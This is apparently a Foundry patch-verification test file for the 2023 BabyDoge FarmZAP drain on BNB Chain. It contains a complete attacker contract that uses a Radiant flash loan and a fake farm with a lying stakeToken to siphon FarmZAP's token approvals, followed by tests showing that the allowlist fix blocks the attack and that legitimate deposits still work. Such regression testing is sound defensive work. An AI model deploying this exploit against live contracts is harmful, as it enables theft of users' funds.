// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the BabyDoge FarmZAP drain (May 2023).
//
// The fix (patch/fix.diff): buyTokensAndDepositOnBehalf and
// buyLpTokensAndDepositOnBehalf require isAllowedFarm[farm] before they move
// tokens. The deployer (a constant — an etch does not re-run the constructor)
// registers farms with setAllowedFarm. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain
// contract's compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the EVM
// Playground runs in "Patched" mode.
//
// The functionality tests deposit through the patched zap into two BabyDoge
// farms that existed at the fork block and that FarmZAP had already deposited
// into (FarmZAP holds an allowance to each, set by its own _approveIfRequired).
// The offline fork dump never touched them, so patch/fixtures/real-farms-28593354.json
// carries their code, the BabyDoge factory's code and the 38 storage slots the
// tests read, all read from BSC at block 28,593,354 with eth_getCode /
// eth_getStorageAt. Run online against that block, the same deposits give the
// same numbers.
//
// Run offline: _shared/run_poc.sh 2023-05-BabyDogeCoin_exp -vv

interface IFarm {
    function depositOnBehalf(uint256 amount, address account) external;
    function stakeToken() external returns (address);
}

/// ERC20FarmFixEnd (BabyDoge FAAS) views used by the functionality tests.
interface IBabyDogeFarm {
    function stakeToken() external view returns (address);
    function stakePPS() external view returns (uint256);
    function stakeTotalShares() external view returns (uint256);
    function earlyWithdrawalFee() external view returns (uint256);
    function minimumLockTime() external view returns (uint256);
    function userInfo(address) external view returns (uint256 shares, uint256 rewardDebt, uint256 depositBlock);
}

interface IFarmZAP {
    function buyTokensAndDepositOnBehalf(
        IFarm farm,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path
    ) external payable returns (uint256);

    function buyLpTokensAndDepositOnBehalf(
        IFarm farm,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path0,
        address[] calldata path1
    ) external payable returns (uint256);

    function setAllowedFarm(address farm, bool allowed) external;
    function isAllowedFarm(address farm) external view returns (bool);
}

IFarmZAP constant ZAP = IFarmZAP(0x451583B6DA479eAA04366443262848e27706f762);
address constant FARM_ADMIN = 0x85d30747868a5081f53BC7B9450301e761620a4f;

/// The DeFiHackLabs attack from test/BabyDogeCoin_exp.sol, moved into its own
/// contract so it can run against both versions. depositOnBehalf is a no-op and
/// stakeToken lies, exactly as in the original test.
contract BabyDogeAttacker {
    IERC20 constant BABYDOGE = IERC20(0xc748673057861a797275CD8A068AbB95A902e8de);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    Uni_Pair_V2 constant Pair = Uni_Pair_V2(0xc736cA3d9b1E90Af4230BD8F9626528B3D4e0Ee0);
    IAaveFlashloan constant Radiant = IAaveFlashloan(0xd50Cf00b6e600Dd036Ba8eF475677d816d6c4281);
    uint256 i;

    function run() external {
        address[] memory assets = new address[](1);
        assets[0] = address(WBNB);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 80_000 * 1e18;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        Radiant.flashLoan(address(this), assets, amounts, modes, address(0), new bytes(0), 0);
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        WBNB.approve(address(Radiant), amounts[0] + premiums[0]);
        WBNB.withdraw(80_000 * 1e18);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BABYDOGE);
        ZAP.buyTokensAndDepositOnBehalf{value: 80_000 ether}(IFarm(address(this)), 80_000 * 1e18, 0, path);
        BABYDOGEToWBNBInPancake();
        BABYDOGE.transferFrom(address(ZAP), address(BABYDOGE), BABYDOGE.balanceOf(address(ZAP)) - 1);
        BABYDOGE.transferFrom(address(ZAP), address(this), 1);
        WBNBToBABYDOGEInPancake();
        WBNB.withdraw(0.001 ether);
        ZAP.buyTokensAndDepositOnBehalf{value: 0.001 ether}(IFarm(address(this)), 1e15, 0, path);
        BABYDOGEToWBNBInFarmZAP();
        return true;
    }

    function BABYDOGEToWBNBInPancake() internal {
        (uint256 WBNBReserve, uint256 BABYReserve,) = Pair.getReserves();
        BABYDOGE.transferFrom(address(ZAP), address(Pair), BABYReserve * 769 / 1000);
        uint256 amountIn = BABYDOGE.balanceOf(address(Pair)) - BABYReserve;
        uint256 amountOut = (9975 * amountIn * WBNBReserve) / (10_000 * BABYReserve + 9975 * amountIn);
        Pair.swap(amountOut, 0, address(this), new bytes(0));
    }

    function WBNBToBABYDOGEInPancake() internal {
        (uint256 WBNBReserve, uint256 BABYReserve,) = Pair.getReserves();
        WBNB.transfer(address(Pair), WBNBReserve * 767 / 1000);
        uint256 amountIn = WBNB.balanceOf(address(Pair)) - WBNBReserve;
        uint256 amountOut = (9975 * amountIn * BABYReserve) / (10_000 * WBNBReserve + 9975 * amountIn);
        Pair.swap(0, amountOut, address(ZAP), new bytes(0));
    }

    function BABYDOGEToWBNBInFarmZAP() internal {
        BABYDOGE.transferFrom(address(ZAP), address(this), BABYDOGE.balanceOf(address(ZAP)));
        BABYDOGE.approve(address(ZAP), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BABYDOGE);
        path[1] = address(WBNB);
        ZAP.buyTokensAndDepositOnBehalf(IFarm(address(this)), BABYDOGE.balanceOf(address(this)), 0, path);
        WBNB.transferFrom(address(ZAP), address(this), WBNB.balanceOf(address(ZAP)));
    }

    receive() external payable {}

    function depositOnBehalf(uint256, address) external {}

    function stakeToken() external returns (address) {
        i++;
        if (i != 3) {
            return address(BABYDOGE);
        } else {
            return address(WBNB);
        }
    }
}

contract BabyDogeCoinPatchTest is Test {
    IERC20 constant BABYDOGE = IERC20(0xc748673057861a797275CD8A068AbB95A902e8de);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    uint256 constant ATTACK_PROFIT = 428_359_232_393_301_834_793;
    string constant PATCHED_RUNTIME = "patch/runtime/0x451583b6da479eaa04366443262848e27706f762.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_593_354);
        vm.label(address(ZAP), "FarmZAP");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(BABYDOGE), "BABYDOGE");
        vm.label(FARM_ADMIN, "FarmZAP deployer");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(ZAP), code);
    }

    /// Control: the unpatched zap still pays the flash-loan round trip.
    function test_vulnerable_exploitProfits() public {
        BabyDogeAttacker attacker = new BabyDogeAttacker();
        uint256 zapBabyBefore = BABYDOGE.balanceOf(address(ZAP));
        uint256 zapWbnbBefore = WBNB.balanceOf(address(ZAP));
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", profit, 18);
        emit log_named_decimal_uint("vulnerable: FarmZAP BABYDOGE before", zapBabyBefore, 9);
        emit log_named_decimal_uint("vulnerable: FarmZAP BABYDOGE after", BABYDOGE.balanceOf(address(ZAP)), 9);
        emit log_named_decimal_uint("vulnerable: FarmZAP WBNB before", zapWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: FarmZAP WBNB after", WBNB.balanceOf(address(ZAP)), 18);
        assertEq(profit, ATTACK_PROFIT, "vulnerable profit");
    }

    /// The same attack reverts on the allowlist check. FarmZAP keeps its tokens.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BabyDogeAttacker attacker = new BabyDogeAttacker();
        uint256 zapBabyBefore = BABYDOGE.balanceOf(address(ZAP));
        uint256 zapWbnbBefore = WBNB.balanceOf(address(ZAP));
        vm.expectRevert(bytes("Farm not allowed"));
        attacker.run();
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: FarmZAP BABYDOGE", BABYDOGE.balanceOf(address(ZAP)), 9);
        emit log_named_decimal_uint("patched: FarmZAP WBNB", WBNB.balanceOf(address(ZAP)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker must not keep WBNB");
        assertEq(BABYDOGE.balanceOf(address(ZAP)), zapBabyBefore, "FarmZAP BABYDOGE unchanged");
        assertEq(WBNB.balanceOf(address(ZAP)), zapWbnbBefore, "FarmZAP WBNB unchanged");
        assertFalse(ZAP.isAllowedFarm(address(attacker)), "attacker farm stays unlisted");
    }

    // ---- functionality: farms users were already zapping into ----------------

    // ERC20FarmFixEnd farms deployed by BabyDoge's FarmDeployer20FixEnd
    // 0xf0e1fE38542B0daE38921eB479458DF91DA48B59 (CREATE nonces 22 and 37).
    address constant TOKEN_FARM = 0x4AD831255656614B405751A51764c323696601a2; // stakes BABYDOGE
    address constant LP_FARM = 0xa03dE6e7e7264EfA048E42F980e4D2B7E9d9f7b3; // stakes the WBNB/BABYDOGE LP
    IERC20 constant BABYDOGE_WBNB_LP = IERC20(0x0536c8b0c3685b6e3C62A7b5c4E8b83f938f12D1);
    string constant REAL_FARMS = "patch/fixtures/real-farms-28593354.json";

    /// Loads the real code and storage (block 28,593,354) the offline dump lacks.
    function _loadRealFarms() internal {
        string memory j = vm.readFile(REAL_FARMS);
        address[] memory codeAccounts = vm.parseJsonAddressArray(j, ".codeAccounts");
        bytes[] memory codes = vm.parseJsonBytesArray(j, ".codes");
        for (uint256 k; k < codeAccounts.length; k++) {
            vm.etch(codeAccounts[k], codes[k]);
        }
        address[] memory slotAccounts = vm.parseJsonAddressArray(j, ".slotAccounts");
        bytes32[] memory slots = vm.parseJsonBytes32Array(j, ".slots");
        bytes32[] memory values = vm.parseJsonBytes32Array(j, ".values");
        for (uint256 k; k < slots.length; k++) {
            vm.store(slotAccounts[k], slots[k], values[k]);
        }
    }

    function _shares(address farm, address account) internal view returns (uint256 s) {
        (s,,) = IBabyDogeFarm(farm).userInfo(account);
    }

    /// buyTokensAndDepositOnBehalf into a pre-existing BABYDOGE farm. Until the
    /// deployer registers it the zap refuses it; once registered, a user
    /// (tx.origin == account, which this farm demands because its early-withdrawal
    /// fee and lock are non-zero) gets shares for every token bought, and FarmZAP
    /// keeps nothing. A caller other than the deployer cannot register a farm.
    function test_patched_existingTokenFarmDepositWorks() public {
        _applyPatch();
        _loadRealFarms();
        IBabyDogeFarm farm = IBabyDogeFarm(TOKEN_FARM);
        address user = makeAddr("zapUser");
        vm.deal(user, 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BABYDOGE);

        assertEq(farm.stakeToken(), address(BABYDOGE), "farm stakes BABYDOGE");
        assertGt(farm.earlyWithdrawalFee(), 0, "fee set: depositOnBehalf needs tx.origin == account");
        assertGt(farm.minimumLockTime(), 0, "lock set: depositOnBehalf needs tx.origin == account");
        assertGt(farm.stakeTotalShares(), 0, "farm already has stakers");
        assertGt(BABYDOGE.allowance(address(ZAP), TOKEN_FARM), 0, "FarmZAP had already deposited into this farm");

        vm.prank(user, user);
        vm.expectRevert(bytes("Farm not allowed"));
        ZAP.buyTokensAndDepositOnBehalf{value: 1 ether}(IFarm(TOKEN_FARM), 1 ether, 0, path);

        vm.prank(user);
        vm.expectRevert(bytes("!admin"));
        ZAP.setAllowedFarm(TOKEN_FARM, true);

        vm.prank(FARM_ADMIN);
        ZAP.setAllowedFarm(TOKEN_FARM, true);
        assertTrue(ZAP.isAllowedFarm(TOKEN_FARM));

        uint256 farmBalBefore = BABYDOGE.balanceOf(TOKEN_FARM);
        uint256 zapBalBefore = BABYDOGE.balanceOf(address(ZAP));
        uint256 sharesBefore = _shares(TOKEN_FARM, user);
        uint256 totalSharesBefore = farm.stakeTotalShares();
        uint256 pps = farm.stakePPS();

        vm.prank(user, user);
        uint256 got = ZAP.buyTokensAndDepositOnBehalf{value: 1 ether}(IFarm(TOKEN_FARM), 1 ether, 0, path);

        uint256 newShares = _shares(TOKEN_FARM, user) - sharesBefore;
        emit log_named_decimal_uint("token farm: BABYDOGE bought and deposited", got, 9);
        emit log_named_decimal_uint("token farm: farm BABYDOGE before", farmBalBefore, 9);
        emit log_named_decimal_uint("token farm: farm BABYDOGE after", BABYDOGE.balanceOf(TOKEN_FARM), 9);
        emit log_named_uint("token farm: user shares minted", newShares);

        assertGt(got, 0, "swap bought BABYDOGE");
        assertEq(BABYDOGE.balanceOf(TOKEN_FARM) - farmBalBefore, got, "farm received every token bought");
        assertEq(newShares, got / pps, "user credited at the farm's price per share");
        assertEq(farm.stakeTotalShares() - totalSharesBefore, newShares, "total shares grew by the user's shares");
        assertEq(BABYDOGE.balanceOf(address(ZAP)), zapBalBefore, "FarmZAP kept no BABYDOGE");
        assertEq(user.balance, 0, "the user's 1 BNB was spent");
    }

    /// buyLpTokensAndDepositOnBehalf into a pre-existing farm that stakes the
    /// WBNB/BABYDOGE LP (also fee + lock, so tx.origin == account).
    function test_patched_existingLpFarmDepositWorks() public {
        _applyPatch();
        _loadRealFarms();
        IBabyDogeFarm farm = IBabyDogeFarm(LP_FARM);
        address user = makeAddr("zapUser");
        vm.deal(user, 1 ether);
        address[] memory path0 = new address[](0); // WBNB is token0
        address[] memory path1 = new address[](2);
        path1[0] = address(WBNB);
        path1[1] = address(BABYDOGE);

        assertEq(farm.stakeToken(), address(BABYDOGE_WBNB_LP), "farm stakes the WBNB/BABYDOGE LP");
        assertGt(farm.earlyWithdrawalFee(), 0, "fee set: depositOnBehalf needs tx.origin == account");
        assertGt(farm.minimumLockTime(), 0, "lock set: depositOnBehalf needs tx.origin == account");
        assertGt(BABYDOGE_WBNB_LP.allowance(address(ZAP), LP_FARM), 0, "FarmZAP had already deposited into this farm");

        vm.prank(user, user);
        vm.expectRevert(bytes("Farm not allowed"));
        ZAP.buyLpTokensAndDepositOnBehalf{value: 1 ether}(IFarm(LP_FARM), 1 ether, 0, path0, path1);

        vm.prank(FARM_ADMIN);
        ZAP.setAllowedFarm(LP_FARM, true);

        uint256 farmLpBefore = BABYDOGE_WBNB_LP.balanceOf(LP_FARM);
        uint256 zapLpBefore = BABYDOGE_WBNB_LP.balanceOf(address(ZAP));
        uint256 zapBabyBefore = BABYDOGE.balanceOf(address(ZAP));
        uint256 zapWbnbBefore = WBNB.balanceOf(address(ZAP));
        uint256 zapBnbBefore = address(ZAP).balance;
        uint256 sharesBefore = _shares(LP_FARM, user);
        uint256 pps = farm.stakePPS();

        vm.prank(user, user);
        uint256 lp = ZAP.buyLpTokensAndDepositOnBehalf{value: 1 ether}(IFarm(LP_FARM), 1 ether, 0, path0, path1);

        uint256 newShares = _shares(LP_FARM, user) - sharesBefore;
        emit log_named_decimal_uint("LP farm: LP minted and deposited", lp, 18);
        emit log_named_decimal_uint("LP farm: farm LP before", farmLpBefore, 18);
        emit log_named_decimal_uint("LP farm: farm LP after", BABYDOGE_WBNB_LP.balanceOf(LP_FARM), 18);
        emit log_named_uint("LP farm: user shares minted", newShares);

        assertGt(lp, 0, "zap minted LP");
        assertEq(BABYDOGE_WBNB_LP.balanceOf(LP_FARM) - farmLpBefore, lp, "farm received every LP token minted");
        assertEq(newShares, lp / pps, "user credited at the farm's price per share");
        emit log_named_uint("LP farm: unused BNB refunded to the user (wei)", user.balance);
        assertEq(BABYDOGE_WBNB_LP.balanceOf(address(ZAP)), zapLpBefore, "FarmZAP kept no LP");
        assertEq(BABYDOGE.balanceOf(address(ZAP)), zapBabyBefore, "FarmZAP kept no BABYDOGE");
        assertEq(WBNB.balanceOf(address(ZAP)), zapWbnbBefore, "FarmZAP kept no WBNB");
        assertEq(address(ZAP).balance, zapBnbBefore, "FarmZAP kept no BNB");
        assertLt(user.balance, 0.0001 ether, "the user's BNB went into the LP; only a dust remainder came back");
    }
}
